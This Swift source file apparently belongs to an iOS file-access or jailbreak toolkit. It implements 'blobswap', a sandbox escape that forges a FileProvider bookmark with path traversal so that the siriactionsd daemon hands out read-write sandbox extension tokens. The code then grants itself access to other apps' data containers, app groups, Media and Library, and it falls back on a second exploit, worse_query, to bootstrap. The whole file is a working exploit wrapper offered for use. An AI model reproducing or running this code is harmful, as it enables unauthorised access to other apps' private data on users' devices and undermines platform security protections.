import Foundation

struct BlobswapMethod: AccessMethod {
    let id = "blobswap"
    let name = "blobswap"
    let credit = "rooootdev"
    let sourceURL = "https://github.com/rooootdev/blobswap"

    let supportedVersions: [ClosedRange<IOSVersion>] = [
        IOSVersion(17, 0, 0)...IOSVersion(27, 3, 0)
    ]

    let requiredEntitlements: [String] = []

    let mechanism =
        "siriactionsd XPC sandbox escape via forged FileProvider bookmark: " +
        "rebuilds a carrier bookmark with a crafted fpid containing " +
        "relative path traversal, resolved by the daemon into a " +
        "read-write sandbox extension token."

    let accessLevel: AccessLevel = .varMobile

    private static let grantPaths: [String] = [
        "/private/var/mobile/Containers/Data/Application",
        "/private/var/mobile/Containers/Shared/AppGroup",
        "/private/var/mobile/Containers/Data/PluginKitPlugin",
        "/private/var/mobile/Media",
        "/private/var/mobile/Library"
    ]

    func activate() throws -> FileHandle {
        let version = IOSVersion.current()
        guard supports(version) else {
            throw AccessError.unsupportedVersion(version)
        }

        if trySetCarrier() || bootstrapAndSetCarrier(version: version) {
            var granted = 0
            for path in Self.grantPaths {
                if bs_grant(path) { granted += 1 }
            }
            if granted > 0 { return PosixFileHandle() }
            throw AccessError.activationFailed(
                "blobswap: no paths granted (siriactionsd may have rejected)")
        }

        throw AccessError.activationFailed(
            "blobswap: carrier bootstrap failed (iCloud Drive or worse_query required)")
    }

    private func trySetCarrier() -> Bool {
        let candidates = [
            "/var/mobile/Library/Mobile Documents/com~apple~CloudDocs",
            "/var/mobile/Library/Mobile Documents"
        ]
        for path in candidates {
            let url = URL(fileURLWithPath: path)
            guard let bookmark = try? url.bookmarkData(
                options: [],
                includingResourceValuesForKeys: nil,
                relativeTo: nil
            ), !bookmark.isEmpty else { continue }

            if hasBookmarkFPID(bookmark) {
                bs_set_carrier(bookmark)
                return true
            }
        }
        return false
    }

    private func bootstrapAndSetCarrier(version: IOSVersion) -> Bool {
        let mobileDocsPath = "/var/mobile/Library/Mobile Documents"
        let fm = FileManager.default

        let alreadyAccessible = fm.isReadableFile(atPath: mobileDocsPath)
        if !alreadyAccessible {
            let bootstrap = WorseQueryMethod()
            guard bootstrap.supports(version),
                  let group = SigningIdentity.resolveAppGroup() else {
                return false
            }
            let altFlags = version.major == 26
            var ok = worse_query(mobileDocsPath, group, altFlags, false) >= 0
            if !ok { ok = worse_query(mobileDocsPath, group, !altFlags, false) >= 0 }
            guard ok else { return false }
        }
        let cloudDocs = mobileDocsPath + "/com~apple~CloudDocs"
        let searchPaths: [String]
        if fm.fileExists(atPath: cloudDocs) {
            searchPaths = [cloudDocs]
        } else {
            guard let entries = try? fm.contentsOfDirectory(atPath: mobileDocsPath) else {
                return false
            }
            searchPaths = entries
                .filter { !$0.hasPrefix(".") }
                .map { mobileDocsPath + "/" + $0 }
        }

        for path in searchPaths {
            let url = URL(fileURLWithPath: path)
            guard let bookmark = try? url.bookmarkData(
                options: [],
                includingResourceValuesForKeys: nil,
                relativeTo: nil
            ), !bookmark.isEmpty, hasBookmarkFPID(bookmark) else { continue }

            bs_set_carrier(bookmark)
            return true
        }
        return false
    }

    private func hasBookmarkFPID(_ data: Data) -> Bool {
        guard data.count > 16 else { return false }
        let hdr = data.readLE32(at: 12)
        guard hdr > 0, hdr < data.count else { return false }
        var tocOff = Int(data.readLE32(at: Int(hdr)))
        var chain = 0
        while tocOff != 0, chain < 8 {
            let t = Int(hdr) + tocOff
            guard t + 20 < data.count else { return false }
            let count = Int(data.readLE32(at: t + 16))
            let next = Int(data.readLE32(at: t + 12))
            guard count <= 256 else { return false }
            for i in 0..<count {
                let e = t + 20 + i * 12
                guard e + 4 < data.count else { return false }
                if data.readLE32(at: e) == 0x2070 { return true }
            }
            tocOff = next
            chain += 1
        }
        return false
    }
}

private extension Data {
    func readLE32(at offset: Int) -> UInt32 {
        guard offset + 4 <= count else { return 0 }
        var value: UInt32 = 0
        _ = withUnsafeBytes { ptr in
            memcpy(&value, ptr.baseAddress!.advanced(by: offset), 4)
        }
        return UInt32(littleEndian: value)
    }
}
